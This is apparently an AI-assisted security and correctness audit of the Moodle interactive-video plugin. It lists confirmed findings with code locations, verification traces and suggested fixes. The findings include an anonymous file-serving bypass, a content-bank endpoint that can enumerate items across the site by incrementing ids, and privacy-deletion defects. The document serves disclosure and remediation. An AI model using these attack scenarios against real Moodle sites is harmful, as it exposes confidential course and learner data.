The guard skips require_login() entirely for these two areas. Core does not compensate: file_pluginfile() (public/lib/filelib.php:4447, the mod_* branch) only checks that $cm->modname matches the component and special-cases 'intro'; every other filearea is handed to the module callback with no login and no uservisible check. So both areas are readable by anonymous internet clients even when $CFG->forcelogin is set, when the course is hidden, when enrolment has ended, or when the activity is restricted by availability rules. 'public' is not a marketing area: local_ivofficeviewer copies the teacher's uploaded document out of the private 'content' area into 'public' on first render (moodle-local_ivofficeviewer/classes/main.php:132-149) precisely so an external viewer service can fetch it, which means every document attached to an office-viewer interaction becomes a permanent unauthenticated URL. The bypass is deliberate upstream and cannot simply be deleted (the third-party viewer fetch would break), but it is undocumented, it is not limited to the interactions that need it, and 'posterimage' has no such requirement at all — poster images are only ever rendered on the course page to logged-in users (manage.php:204-221).

**How it fails:** A teacher attaches a confidential PDF to an office-viewer interaction in a hidden course; rendering copies it into mod_interactivevideo/public/<itemid>. Any enrolled student can then forward the plain pluginfile URL — or it leaks through a browser history, a proxy log, or the third-party viewer's own referrer — and an anonymous visitor with no Moodle account fetches the PDF successfully. The same URL keeps working after the course is hidden, after the student is unenrolled, and on a site running with forcelogin enabled.

<details><summary>Verification</summary>

I tried to refute this on four fronts and it survived all of them.

**1. The guard is real.** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:497`:
```php
if ($filearea != 'public' && $filearea != 'posterimage') {
    require_login($course, true, $cm);
}
```
For those two areas the function falls straight through to `$fs->get_file(...)` (lib.php:505) and `send_stored_file(...)` (lib.php:512). No login, no `uservisible`, no capability, no `$CFG->forcelogin` handling.

**2. Core does not compensate — I verified this rather than assuming it.** `/Users/uaiblaine/dev/moodle-502/public/lib/filelib.php:5287` is the `mod_` branch. It checks only that `$cm->modname !== $modname` (5295) and special-cases `'intro'` (5301-5326, which *does* call `require_course_login` and check `$cminfo->uservisible`). Every other filearea drops to line 5331 and is handed to `$filefunction($course, $cm, $context, $filearea, ...)` with no gate at all. The decisive contrast is the `block_` branch immediately below at 5340-5362, which *does* call `require_course_login($course)` / `require_login()` on forcelogin — proving core's `mod_` contract deliberately delegates the entire authorization burden to the module callback. And `/Users/uaiblaine/dev/moodle-502/public/pluginfile.php` has no login check of its own; it calls `file_pluginfile()` directly at its last line. So the delegation chain really does reach line 497 anonymously.

**3. Both areas are real and populated.** `posterimage` is written at `mod_form.php:639` (`file_prepare_draft_area(... 'posterimage', 0 ...)`) and served via `moodle_url::make_pluginfile_url` at `view.php:411` and `manage.php:213`. (It is absent from `interactivevideo_get_file_areas()` at lib.php:449-457, but that function only feeds the file browser — it is not on the serving path.) The `public` area is populated by the dependant plugin.

**4. The impact is stronger than the candidate claimed, not weaker.** `/Users/uaiblaine/dev/moodle-local_ivofficeviewer/classes/main.php:136-148` copies the teacher's file out of the private `content` area into `public` under component `mod_interactivevideo`, then line 156 builds a plain pluginfile URL. `classes/helper.php:71` and `:74` then hand that URL to `https://docs.google.com/viewer?url=` or `https://view.officeapps.live.com/op/embed.aspx?src=`, embedded as an iframe src at `main.php:181`. Those third parties fetch the URL as anonymous internet clients — which is *why* the bypass exists. So this is not a speculative leak: the URL is transmitted off-site by design, and any enrolled student can read it straight out of the iframe `src`. It then keeps working with no credentials after the course is hidden, after unenrolment, and on a forcelogin site.

**The cmid trap does not apply here and I checked that it wasn't misapplied.** The callback receives `$cm` from core's own `get_context_info_array($contextid)` (filelib.php:4467), a genuine `course_modules` resolution — not a plugin-supplied id. The `public` area's itemid is an annotation item id, but it is never used for an authorization decision, so the instance-id-vs-cmid confusion is not engaged in either direction.

**The `posterimage` sub-claim also holds.** I specifically hunted for a legitimate anonymous consumer (an `og:image` link-preview tag would have justified it). The `og:image` hits at lib.php:1627/1663/1823/1860 are the plugin *scraping* remote oEmbed metadata from video providers — unrelated. The only consumers of the poster image are `view.php:537`, behind `require_login($course, true, $cm)` at view.php:58, and `manage.php:213-221`, behind `require_course_login($courseid)` at manage.php:30. Neither needs anonymous access, so this half of the bypass is pure loss.

**Severity: medium is correct, unchanged.** Attacker privilege is *none* (unauthenticated), but the URL must be obtained rather than enumerated — contextid and itemid are small integers, yet the filename is not guessable. That constraint is what keeps it off `high`, along with the fact that the `public` bypass is partly intentional upstream design that cannot simply be deleted without breaking the viewer. It stays at `medium` rather than dropping lower because acquiring the URL is trivial for any student and it is deliberately handed to third parties.

Remediation nuance worth passing on: the two halves need different fixes. `posterimage` can be gated outright with `require_course_login($course, true, $cm)`, since both its consumers are already behind login. `public` cannot — instead scope the bypass to the items that actually need it (resolve the row's `type` and permit only the office-viewer content type) rather than blanket-exempting the whole area.

</details>

---

### ivplugin_contentbank_getitem authorises on a caller-chosen context but fetches the content bank item by global id

**Where:** `plugins/contentbank/classes/external/getitem.php:77`  
**Verdict:** CONFIRMED

`getitem::execute()` validates and checks `require_capability('moodle/contentbank:access', $context)` against the supplied `contextid` (lines 73-75), then calls `\ivplugin_contentbank\main::get_contentbank_content($id, $contextid)` with an independent `$id`. In that helper (plugins/contentbank/classes/main.php:137-148) `$contextid` is used only for `$PAGE->set_context()`; the item is loaded with `$cb->get_content_from_id($id)`, which resolves by primary key with no context constraint, and the rendered `get_view_content()` HTML is returned as `PARAM_RAW` (line 90).

This is the object-vs-supplied-context mismatch the codebase already fixed in ajax.php: the capability proves the caller may use *their* content bank, and the response comes from *any* content bank on the site. Registered `'ajax' => true` with `services => [MOODLE_OFFICIAL_MOBILE_SERVICE]` (plugins/contentbank/db/services.php), so it is reachable with a mobile token.

Scope of the leak, checked end to end: for core's only content type, `contenttype_h5p::get_view_content()` (moodle-501/public/contentbank/contenttype/h5p/classes/contenttype.php) returns `\core_h5p\player::display($content->get_file_url(), …)`, i.e. markup embedding `/h5p/embed.php?url=<pluginfile URL of the foreign content>`. Fetching that URL is re-checked by `\core_h5p\api::get_content_from_pluginfile_url()`, so the H5P payload itself stays protected — what crosses the boundary is the existence, contextid, itemid and filename of every content bank item on the site, enumerable by incrementing `$id`. A third-party contenttype plugin whose `get_view_content()` returns the content inline rather than an embed URL would leak the content itself.

The sibling `getitems` (plugins/contentbank/classes/external/getitems.php:68) is correct by comparison — `search_contents('', $contextid)` is bounded by the same context the capability was checked in.

**How it fails:** A teacher holding `moodle/contentbank:access` in their own course calls `ivplugin_contentbank_getitem` with `contextid` = their own course context and `id` = 1, 2, 3 … Each valid id returns the embed markup for a content bank item anywhere on the site — including the system content bank and other departments' courses — disclosing the item's context id, file id and filename. Ids that do not exist raise an error, so the same loop is a reliable enumeration oracle for the entire `contentbank_content` table.

<details><summary>Verification</summary>

Traced end to end against the real code and against core on ~/dev/moodle-501. Every link in the candidate's chain holds, and the cmid-means-instance-id trap does not apply here (no interactivevideo id is involved — `id` is a `contentbank_content.id` and `contextid` is a real context id).

1. The mismatch is real and exact.
`plugins/contentbank/classes/external/getitem.php:73-75` builds the context from the caller-supplied `contextid`, calls `validate_context()` and `require_capability('moodle/contentbank:access', $context)`. Line 77 then calls `\ivplugin_contentbank\main::get_contentbank_content($id, $contextid)` with an `$id` that is never related to that context.

2. The helper never constrains by context.
`plugins/contentbank/classes/main.php:137-148`: `$contextid` is consumed only by `$PAGE->set_context($context)` (line 140). The item comes from `$cb->get_content_from_id($id)` (line 142), which in core is a bare primary-key fetch — `moodle-501/public/contentbank/classes/contentbank.php:364-369`: `$DB->get_record('contentbank_content', ['id' => $id], '*', MUST_EXIST)`. No context predicate, no capability check. `content::get_content_type_instance()` (`public/contentbank/classes/content.php:105-109`) instantiates the contenttype with the *content's own* context and the constructor (`public/contentbank/classes/contenttype.php:60-65`) does no authorisation. `is_view_allowed()` is never called.

3. Core does the check the plugin omits — this is the canonical comparison.
`moodle-501/public/contentbank/view.php:36-38` resolves the record first, then `context::instance_by_id($record->contextid, MUST_EXIST)` and `require_capability('moodle/contentbank:access', $context)`, and at line 62 additionally enforces `$content->is_view_allowed()`. `getitem` does neither. Note that `contentbank::search_contents()` filters by `is_view_allowed()` (`contentbank.php:210-213`), which is why the sibling `getitems.php:66-69` is safe — same context for the capability and the query.

4. Reachability and privilege are realistic.
`plugins/contentbank/db/services.php:39-45` registers it with `'ajax' => true`, so any logged-in user can call it through `lib/ajax/service.php` with a session + sesskey; the mobile service is a bonus, not a requirement. `moodle/contentbank:access` is `CONTEXT_COURSE` with archetypes manager/coursecreator/editingteacher (`moodle-501/public/lib/db/access.php:2545-2553`) — an ordinary editing teacher in one course. `validate_context()` on their own course context passes. The legitimate caller (`plugins/contentbank/amd/src/util.js:36-47`) always passes the same context it listed from, confirming the parameter was never meant to be independent.

5. The failure scenario holds, including the oracle.
`MUST_EXIST` makes a nonexistent id throw `dml_missing_record_exception`, which the external API returns as an error — a clean existence oracle over the whole `contentbank_content` table by incrementing `$id`.

6. Impact — the candidate's conservative framing is right, and I found one chain it understates.
For core's only contenttype, `contenttype_h5p::get_view_content()` (`public/contentbank/contenttype/h5p/classes/contenttype.php:66-70`) returns `\core_h5p\player::display($fileurl, new stdClass(), true)`. With `$displayedit` defaulting to false, `player::display()` (`public/h5p/classes/player.php:165-190`) does no capability work at all — it just builds `/h5p/embed.php?url=<pluginfile URL>`. So the response discloses the foreign item's contextid, itemid and filename (`content::get_file_url()`, `content.php:370-384`), plus it fires a `contentbank_content_viewed` event for foreign content attributed to the caller (`contenttype.php:240-244`). The candidate is correct that the H5P payload is re-gated: `embed.php` → `api::get_content_from_pluginfile_url()` → `can_access_pluginfile_hash()` (`public/h5p/classes/api.php:496-585`) requires `require_course_login($course)` for CONTEXT_COURSE/MODULE.

Where it understates: for items in the **system or category** content bank, neither `can_access_pluginfile_hash()` (no branch matches CONTEXT_SYSTEM; COURSECAT only under `forcelogin`) nor core's pluginfile handler (`public/lib/filelib.php:5233-5244` — `require_login()` only for SYSTEM/COURSECAT on the `public` filearea) requires anything beyond an authenticated non-guest session. So the disclosed URL for a system/category-bank item is directly fetchable, turning enumeration into actual package retrieval. Core normally gates *discovery* of those items behind `contentbank:access` at system/category level; this endpoint removes that gate. Separately, skipping `is_view_allowed()` lets a teacher pull the URL of an **unlisted** item in their own course bank owned by a colleague — and there `require_login($course)` passes for them, so the content itself is retrievable.

Not confirmed as stated: nothing here leaks the item *name* (h5p's `get_view_content` returns only the embed markup plus `parent::get_view_content()`'s empty string), and the "third-party contenttype leaks content inline" part is hypothetical.

Severity medium is right: read-only information disclosure, site-wide and enumerable, requiring a teacher-level actor, bypassing two checks core performs on the same object. Fix is to mirror `contentbank/view.php` — resolve the context from the record's own `contextid`, require the capability there, honour `is_view_allowed()`, and stop trusting the `contextid` parameter for anything but `$PAGE`.

</details>

---

### Static caches in the backup/restore task and step classes limit course settings to one backup and one restore per PHP process

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/backup_interactivevideo_activity_task.class.php:42`  
**Verdict:** CONFIRMED

define_my_steps() memoises both the controller type (static $type) and a done-flag (static $processed) in function statics that are never keyed by backupid and never reset. $type is resolved once, from the first backup controller seen in the process, and reused for every later controller; $processed, once true, makes every subsequent controller in the process skip the interactivevideo_settings.xml step entirely. The mirror image exists on the restore side: restore_interactivevideo_activity_task.class.php:41 (static $processed), and inside the step itself restore_interactivevideo_course_settings.php:63 (static $process, hard-limits the run to one interactivevideo_settings row per process) and :106 (static $processestype, accumulates types across restores so the second restore skips every default it already saw). base_plan::execute() builds and executes tasks in the same request, and cron runs many adhoc tasks — \core\task\asynchronous_copy_task, asynchronous_backup_task, asynchronous_restore_task — sequentially in one PHP process, so this is the normal path, not an edge case. The failure is silent: no warning, no log line, the backup simply lacks the file and the restore simply inserts nothing.

**How it fails:** Two course copies are queued and cron picks up both in the same run. The first copy carries interactivevideo_settings and interactivevideo_defaults across correctly. The second copy's backup task sees $processed === true, never adds backup_interactivevideo_course_settings, and the copied course silently comes out with no course-level interaction settings and no per-type defaults — administrators discover it only when authors report that course defaults reverted to site defaults.

<details><summary>Verification</summary>

The four statics exist exactly as claimed; I confirmed the line numbers verbatim.

- /Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/backup_interactivevideo_activity_task.class.php:42 `static $type = null;` and :43 `static $processed = false;`, early return at :44-46, `$processed = true` at :58.
- /Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/restore_interactivevideo_activity_task.class.php:41 `static $processed = false;`, early return at :45-47, set true at :65.
- /Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/restore_interactivevideo_course_settings.php:63 `static $process = false;` (process_interactivevideosetting) and :106 `static $processestype = [];` (process_defaultinfos).

None is keyed by backupid/restoreid and none is ever reset (grepped the whole backup/moodle2 tree). They are PHP function statics, so they live for the whole process, not the object. Within one course backup the dedup is intentional — a course with two IV activities would otherwise emit interactivevideo_settings.xml twice — so the defect is precisely that the flag survives into the next controller in the same process.

The cmid-means-instance-id trap does not apply (no id resolution involved), and no privilege boundary is crossed, so this is a correctness/data-loss defect, not a security one. Medium is right, not high: silent loss of course-level IV settings and per-type defaults, re-enterable by hand, no user data, no authorisation impact.

Reachability, verified against /Users/uaiblaine/dev/moodle-501:

1. Cron runs many adhoc tasks sequentially in ONE unforked PHP process. public/lib/classes/cron.php:271-327 loops `\core\task\manager::get_next_adhoc_task()` and calls `run_inner_adhoc_task()`, which invokes `$task->execute()` in-process (public/lib/classes/cron.php:520). Process-lifetime statics are therefore shared across operations.

2. BACKUP side — confirmed via automated course backups, a stronger path than the one the candidate named. `\core\task\course_backup_task::execute()` (public/lib/classes/task/course_backup_task.php:74) calls `backup_cron_automated_helper::launch_automated_backup()`, which does `new backup_controller(backup::TYPE_1COURSE, ...)` at public/backup/util/helper/backup_cron_helper.class.php:456. `backup_controller::__construct` calls `load_plan()` (backup_controller.class.php:210 -> :625-628 `$this->plan->build()`), so `define_my_steps()` runs inside the cron process. One adhoc task per course, many per cron run: the first course's backup carries interactivevideo_settings.xml, every subsequent course in that process silently does not. `backup::TYPE_1COURSE === 'course'` (public/backup/backup.class.php:39), so the `$type === 'course'` branch at :52 is the one taken and `$processed` really does latch.

3. RESTORE side — confirmed via course copy. `\core\task\asynchronous_copy_task::execute()` calls `$rc->prepare_copy()` (public/lib/classes/task/asynchronous_copy_task.php:120), and `prepare_copy()` calls `load_plan()` -> `$this->plan->build()` (restore_controller.class.php:600, :628-645), so the restore plan IS built inside the cron process. Two copies picked up in one cron run: the second copy's `restore_interactivevideo_activity_task::define_my_steps()` sees `$processed === true` at :45, never adds `restore_interactivevideo_course_settings`, and the copied course ends with no interactivevideo_settings row and no interactivevideo_defaults rows. Even if the step were added, restore_interactivevideo_course_settings.php:63 and :106 would suppress the inserts a second time.

One correction to the failure_scenario's causal chain, which does not change the outcome. On the copy path the BACKUP controller is not built in cron: `copy_helper::create_copy()` does `new \backup_controller(...)` at public/backup/util/helper/copy_helper.class.php:89 in the originating web request, and asynchronous_copy_task.php:65 only `load_controller()`s (unserialises) it. So the second copy fails through the restore-side static at restore_interactivevideo_activity_task.class.php:41, not through backup_interactivevideo_activity_task.class.php:43. The described end state — second copied course silently missing course-level settings and per-type defaults — is exactly right; only the originating file is misattributed. The backup-side static has its own fully reachable path (item 2 above).

Additional variant the candidate did not name, also real: `$type` at :42 is resolved from the first controller seen and never re-queried. A process that first handles an activity-level backup latches `$type = 'activity'`; a course backup later in the same process then fails the `$type === 'course'` test at :52 and omits the settings step without ever setting `$processed`.

Not a false positive: no unrealistic precondition (automated backups and queued course copies are default-path operations), core does not prevent it (core explicitly reuses one process for many adhoc tasks), and the failure is silent — no warning, no log line.

Fix shape: key each static on `$this->get_backupid()` / `$this->get_restoreid()` (e.g. `static $processed = []` indexed by that id), or drop the statics and dedup by checking whether the step was already added to the current plan.

</details>

---

### delete_data_for_all_users_in_context accepts any context level and joins course_modules without a module filter, deleting an unrelated activity's data

**Where:** `classes/privacy/provider.php:273`  
**Verdict:** CONFIRMED

Unlike delete_data_for_users (line 319) and delete_data_for_user (lines 365-370), this method has no context-level guard, and both of its statements join `JOIN {course_modules} cm ON cm.instance = iv.id JOIN {context} c ON c.instanceid = cm.id WHERE c.id = :contextid` (lines 281-286 and 297-302) with neither `c.contextlevel = CONTEXT_MODULE` nor a `{modules} m ON m.id = cm.module AND m.name = 'interactivevideo'` restriction. get_contexts_for_userid (line 96) and get_users_in_context (line 135) both apply those restrictions, so the omission here is inconsistent with the rest of the same file.

Core calls this method for EVERY registered component on EVERY context handed to it: \core_privacy\manager::delete_data_for_all_users_in_context loops the whole component list without filtering by context level (moodle-501/public/privacy/classes/manager.php:471-497), and tool_dataprivacy drives it with course contexts (expired_contexts_manager.php:442), with every child context of an expiring user context, and with the user context itself (expired_contexts_manager.php:512 and 532). Because the join keys are raw id numbers from different sequences, a value collision is the normal case, not an exotic one.

When the passed context is not an interactivevideo module context, `c.instanceid` is a course id, a user id, or another module's cm id, and the query matches whichever course_modules row happens to carry that id, then whichever interactivevideo instance happens to share that cm's `instance` value. The rows are removed with delete_records_list, and the plugin has no backup of them.

**How it fails:** A site admin or DPO runs the tool_dataprivacy expired-contexts purge (or approves deletion for one expired user). expired_contexts_manager::delete_expired_user_context calls delete_data_for_all_users_in_context on user context of user id 57. Here $context->contextlevel is CONTEXT_USER and $context->instanceid is 57, but nothing checks that: the query joins {course_modules} cm on cm.id = 57. If course module 57 is any activity whose instance id equals an existing interactivevideo id (for example a mod_page with instance 12 while interactivevideo id 12 exists, or the IV cm itself), every interactivevideo_completion and interactivevideo_log row of that unrelated activity is deleted for ALL its learners — progress, XP and submitted answers — while the user actually being erased may have no data there at all. The operation is irreversible and silent; the tool reports success.

<details><summary>Verification</summary>

CONFIRMED on the code and on the call path; severity corrected to medium because reachability is gated behind an optional, deliberately-configured admin subsystem and there is no attacker control.

Code, classes/privacy/provider.php:273-307. delete_data_for_all_users_in_context has no context-level guard, unlike delete_data_for_users (:319, is_a(..., \context_module::class)) and delete_data_for_user (:365-370, CONTEXT_MODULE filter). Both statements (:281-286 and :297-302) read "JOIN {course_modules} cm ON cm.instance = iv.id JOIN {context} c ON c.instanceid = cm.id WHERE c.id = :contextid" with neither c.contextlevel = CONTEXT_MODULE nor JOIN {modules} m ON m.id = cm.module AND m.name = 'interactivevideo' — both of which the same file applies in get_contexts_for_userid (:96-97) and get_users_in_context (:135). Since c.id is pinned, the join resolves to one cm row (cm.id = c.instanceid), then to the single interactivevideo with id = cm.instance, then delete_records_list removes every completion (:289) and log (:305) row of that instance.

The cmid-means-instance-id trap does not rescue it: ivc.cmid is correctly joined as the instance id (JOIN {interactivevideo} iv ON iv.id = ivc.cmid), matching CLAUDE.md. The defect is purely the two missing restrictions.

Core call path verified. moodle-501/public/privacy/classes/manager.php:471-497 loops get_component_list() and calls delete_data_for_all_users_in_context on every component with no context-level filtering. Production drivers, all in admin/tool/dataprivacy/classes/expired_contexts_manager.php: :532 passes the user context itself (instanceid = a userid) — the candidate's scenario verbatim; :512 passes every child context of that user context; :442 passes any fully-expired course-dependant context, and get_nested_expiry_info_for_courses (:167-210) selects the course context plus every descendant, so sibling module contexts of other activity types are included. mod_quiz (:345-349) and mod_data (:403-407) both bail on non-module contexts, which is why the convention exists.

Corrections to the candidate. (a) It undersells the likelier variant: a legitimate CONTEXT_MODULE context of a different module type in an expiring course, where cm.instance is a page/label/forum id colliding with a small, dense interactivevideo.id. A course purge iterates dozens of such contexts, so a hit is probable rather than exotic. (b) It oversells reachability: expired_contexts_manager short-circuits on data_registry::defaults_set() (:555, :896) and tool_dataprivacy/automaticdatadeletionapproval defaults to 0 (settings.php:42-44), so the site must have deliberately configured the GDPR data registry. There is no attacker control at any point — this is admin-triggered, silent, irreversible data loss, an integrity defect rather than a crossed privilege boundary. Hence medium, not high.

Related, same root cause, narrower: delete_data_for_users (:326-352) and delete_data_for_user (:379-407) guard the context level but still omit the {modules} m ... m.name = 'interactivevideo' filter, so a non-IV module context whose cm.instance collides deletes those listed users' rows in an unrelated IV activity. export_user_data (:186-190, :224-228) shares the omission but only ever exports the requesting user's own rows, so it is a mislabelling issue, not a leak.

Fix: early "if (!$context instanceof \context_module) { return; }" at :274, plus the {modules} name join added to all four delete/export statements.

</details>

---

### Privacy deletion removes interactivevideo_log rows but leaves the learner's uploaded files in the attachments/text1/text2/text3 areas

**Where:** `classes/privacy/provider.php:305`  
**Verdict:** CONFIRMED

All three deletion methods delete log rows only — line 305 (delete_data_for_all_users_in_context), line 351 (delete_data_for_users) and line 406 (delete_data_for_user) — and never touch the file areas keyed by those log ids. Every other deletion path in the plugin does: interactivevideo_util::delete_progress_by_id (locallib.php:1625-1631), delete_progress_by_ids (locallib.php:1676-1682), delete_completion_data (locallib.php:2041-2048), ajax.php:163-166 and the course-reset path lib.php:1234-1256 all call delete_area_files for 'attachments', 'text1', 'text2' and 'text3' before deleting the rows. The provider is the only path that skips it.

Those areas hold learner-submitted content, not authoring content: local_ivform writes the submitter's uploads and editor images into component mod_interactivevideo, filearea 'text1', itemid = the interactivevideo_log row id, in the module context (/Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:1095-1101, with $filecomponent set to 'mod_interactivevideo' at line 60), and reads them back at classes/external/get_log.php:82-102 and classes/external/download_submission_files.php:85-92. The four areas are also declared browsable in interactivevideo_get_file_areas (lib.php:452-456) and backed up per log id (backup/moodle2/backup_interactivevideo_stepslib.php:138-141).

Once the log row is gone, nothing in the plugin will ever delete those files again — no code path enumerates orphaned itemids — so the learner's uploaded documents and images stay in mdl_files and on disk indefinitely after an approved erasure.

**How it fails:** A student uploads a CV and a photo in an ivform interaction; the files land in context 4711, component mod_interactivevideo, filearea text1, itemid 8302 (the log row id). The student files a GDPR erasure request; the DPO approves it and core calls delete_data_for_user. Line 406 deletes interactivevideo_log row 8302, but the two files remain in mdl_files under contextid 4711 / itemid 8302 forever, still retrievable by anyone able to reconstruct the pluginfile URL, and still present in any subsequent course backup taken from that context.

<details><summary>Verification</summary>

CONFIRMED — the core defect holds end to end, with two corrections to the stated consequences.

1. The provider really does delete only rows. classes/privacy/provider.php:273 (delete_data_for_all_users_in_context), :314 (delete_data_for_users) and :360 (delete_data_for_user) each end with $DB->delete_records_list('interactivevideo_log', 'id', $logids) at lines 305, 351 and 406. get_file_storage()/delete_area_files appears nowhere in the file — a repo-wide grep for delete_area_files returns zero hits under classes/privacy/.

2. Every other deletion path in the plugin does clean those four areas, so the omission is an inconsistency, not a deliberate design: locallib.php:1627-1630 (delete_progress_by_id), locallib.php:1678-1681 (delete_progress_by_ids), locallib.php:2044-2047 (delete_completion_data), ajax.php:163-166, and the course-reset path lib.php:1252-1255.

3. Core does not compensate. /Users/uaiblaine/dev/moodle-501/public/privacy/classes/manager.php:388-421 and :471-497 dispatch to the component's own delete_data_for_* and then to local\request\helper, whose delete_data_for_user (privacy/classes/local/request/helper.php:116-121) and delete_data_for_all_users_in_context (:104-107) only forward to delete_data_for_user_in_course_module / delete_data_for_all_users_in_context_course_module (:281-307), which call \core_completion\privacy\provider::delete_completion and nothing else. No file-area cleanup anywhere in the core pipeline, so the plugin is solely responsible and does not do it.

4. The files are genuinely learner-submitted personal data. /Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:60 and :996 set $filecomponent = 'mod_interactivevideo' for the non-flexbook case; :1095-1101 calls file_save_draft_area_files($newdraftitemid, $data['contextid'], $filecomponent, 'text1', $data['id']) where $data['id'] is the interactivevideo_log row id assigned at :1002 (insert) or :1005 (existing submission). Read back at local_ivform classes/external/get_log.php:86-102 and download_submission_files.php:85-92.

5. cmid trap applied and it does NOT invalidate the finding. The provider's SQL joins iv.id = ivl.cmid and iv.id = ivc.cmid — it correctly treats cmid as the interactivevideo instance id, then reaches course_modules via cm.instance = iv.id. The log rows genuinely are matched and deleted; the defect is purely the missing file cleanup, not a mis-resolution that would make the deletion a no-op.

6. Reachability of the orphaned files: interactivevideo_pluginfile (lib.php:495-517) performs only require_login($course, true, $cm) for non-'public'/'posterimage' areas, then fs->get_file() with the caller-supplied itemid and filename — no ownership check and no check that the owning log row still exists. An orphaned file therefore stays downloadable to any user who can enter the course module and knows itemid + filename.

TWO CLAIMS IN THE CANDIDATE ARE WRONG and I corrected them:
- "still present in any subsequent course backup" is FALSE. backup/moodle2/backup_interactivevideo_stepslib.php:138-141 annotates the four areas with $log->annotate_files('mod_interactivevideo', <area>, 'id'); annotation is driven by the surviving interactivevideo_log rows (source table set at :133). With the row deleted, its itemid is never annotated and the files are not included in the backup.
- The "declared browsable" implication is misleading. interactivevideo_get_file_areas (lib.php:448-458) does list the areas, but interactivevideo_get_file_info (lib.php:477-479) returns null unconditionally, so the file browser never exposes them.

SEVERITY: downgraded high -> medium. This is a right-to-erasure/data-retention failure that occurs on every erasure request with no attacker required, and the residual files remain fetchable via pluginfile. But it grants no access that did not already exist: interactivevideo_pluginfile never restricted these files to their owner in the first place, so the erasure failure fails to remove exposure rather than creating it, and the wrongly-claimed backup and file-browser amplification do not occur. The fix is a straight port of the locallib.php:1627-1630 loop into all three provider methods, collecting the log ids and their context id before the delete_records_list call.

</details>

---

### ivplugin_contentbank_getitem renders any content bank item on the site by id

**Where:** `plugins/contentbank/classes/external/getitem.php:73`  
**Verdict:** CONFIRMED

The item `id` and the `contextid` are two independent parameters. The capability check is `require_capability('moodle/contentbank:access', $context)` on the context the *caller* named (lines 73-75); the id is then handed straight to main::get_contentbank_content (plugins/contentbank/classes/main.php:137-148), which calls `$cb->get_content_from_id($id)`. Core's get_content_from_id is `$DB->get_record('contentbank_content', ['id' => $id], '*', MUST_EXIST)` — it loads by id alone and never consults the context. The two values are never reconciled, so proving access to context X authorises reading an item that lives in context Y.

Core's own contentbank/view.php shows the required shape: it reads the record first, derives `$context = context::instance_by_id($record->contextid)`, requires the capability *there*, and then calls `$content->is_view_allowed()`. This plugin does none of the three. Impact scales with the item's context: for CONTEXT_SYSTEM and CONTEXT_COURSECAT items, core_h5p\api::can_access_pluginfile_hash (h5p/classes/api.php:496-585) applies no capability check at all beyond login, so the embedded H5P fully renders for the attacker — precisely the site- and category-level content bank that is normally restricted to managers. Core's contentbank_content_viewed event is also fired against the foreign record (contentbank/classes/contenttype.php:241-243), writing a view log entry in a context the actor has no rights in.

Raising this endpoint's authorisation is safe for learners: getitem is only reached from the authoring preview (`getcontent` at plugins/contentbank/amd/src/util.js:36-53, bound to the `.contentbankview` click at line 85). The learner playback path goes through Base.render / the hardened interactivevideo_output_fragment_getcontent instead, so no student path calls this WS.

**How it fails:** A user who is an editing teacher in course A (granting moodle/contentbank:access there) and merely a student in course B calls ivplugin_contentbank_getitem with contextid = course A's context and id = the id of an unpublished H5P quiz in course B's content bank, iterating ids. The response is the rendered content of an item they may not see; where the item sits in the site or category content bank, the H5P renders in full because the embed check requires only login.

<details><summary>Verification</summary>

The mechanism is exactly as described, and I traced it end to end.

**The break itself.** `plugins/contentbank/classes/external/getitem.php:73-77`: the context is built from the caller-supplied `contextid` (`\context::instance_by_id($contextid)`), `validate_context()` and `require_capability('moodle/contentbank:access', $context)` are applied to *that* context, and then `$id` — an independent `PARAM_INT` parameter — is passed unreconciled to `\ivplugin_contentbank\main::get_contentbank_content($id, $contextid)`. That helper (`plugins/contentbank/classes/main.php:137-148`) only uses `$contextid` for `$PAGE->set_context()`; the record comes from `$cb->get_content_from_id($id)`, which in core is `$DB->get_record('contentbank_content', ['id' => $id], '*', MUST_EXIST)` (`moodle-501/public/contentbank/classes/contentbank.php:364-369`) — id alone, context never consulted. Nothing downstream re-checks; `get_view_content()` ignores `$contextid` entirely. So the capability is proven in context X and the object is read from context Y.

Core's own `contentbank/view.php:36-38,62` is the counter-example the candidate cites, and it is accurate: read the record, `context::instance_by_id($record->contextid)`, `require_capability` *there*, then `is_view_allowed()`. This endpoint does none of the three, and `content::is_view_allowed()` (`contentbank/classes/content.php:391-405`) — the check that hides unlisted/private items — is never reached.

**The cmid trap does not apply.** No `cmid` is involved; both parameters are what their names say (a real `context.id` and a real `contentbank_content.id`), so the "instance id vs course_modules.id" confusion that produced the earlier findings is not in play here.

**Privilege boundary is real, not theoretical.** `moodle/contentbank:access` defaults to manager/coursecreator/editingteacher (`lib/db/access.php:2545-2553`), so the actor needs to be an editing teacher in exactly one course — then `id` is freely enumerable. The function is registered `ajax => true` plus `MOODLE_OFFICIAL_MOBILE_SERVICE` (`plugins/contentbank/db/services.php:39-45`), so it is reachable from `lib/ajax/service.php` and by token.

**Impact verified, with one correction.** For H5P, `get_view_content` returns `\core_h5p\player::display($content->get_file_url(), ...)` (`contentbank/contenttype/h5p/classes/contenttype.php:66-70`), i.e. an `/h5p/embed.php?url=<pluginfile URL>` iframe. Whether it renders depends on `core_h5p\api::can_access_pluginfile_hash` (`h5p/classes/api.php:496-586`), which I read: CONTEXT_SYSTEM has no branch at all, CONTEXT_COURSECAT only honours `$CFG->forcelogin`, and CONTEXT_COURSE goes through `require_course_login`. `contentbank` files are served by `filelib.php:5233-5244` with `require_login()` / `require_login($course)` and *no* `contentbank:access` check. So the candidate's two headline cases hold: site- and category-level content bank items (normally manager-only) render in full, and course items in any course the actor is merely enrolled in render in full — which is precisely the stated failure scenario (teacher in A, student in B). Core's `contentbank_content_viewed` event also fires against the foreign record (`contentbank/classes/contenttype.php:240-244`).

The one over-statement: for an item in a course the actor is *not* enrolled in, the embed and the pluginfile fetch are both blocked by `require_course_login`, so that case degrades from "renders the content" to "leaks the item's existence, its contextid and its filename via the returned URL, plus a spurious view log entry". The title's "any item on the site" is therefore too strong for that sub-case.

